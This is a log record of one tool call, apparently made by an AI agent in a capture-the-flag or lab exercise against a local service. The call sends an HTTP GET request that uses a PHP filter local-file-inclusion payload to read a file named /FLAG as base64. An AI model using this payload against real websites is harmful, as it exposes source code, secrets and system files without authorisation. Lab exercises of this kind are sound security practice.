# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, success if response contains base64-encoded PHP source (body size differs from normal 9172); previous compose nodes got mixed and this exact test was never executed properly","directly_call_identifier":"index_page_php_filter_test","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","keyword":"base64","method":"GET","packet":"GET /index.php?page=php://filter/convert.base64-encode/resource=/FLAG HTTP/1.1\nHost: 127.0.0.1:32867\nUser-Agent: Mozilla/5.0\nAccept: text/html,application/xhtml+xml\n","redirect-times":0,"show-request":"yes","timeout":10}}
```

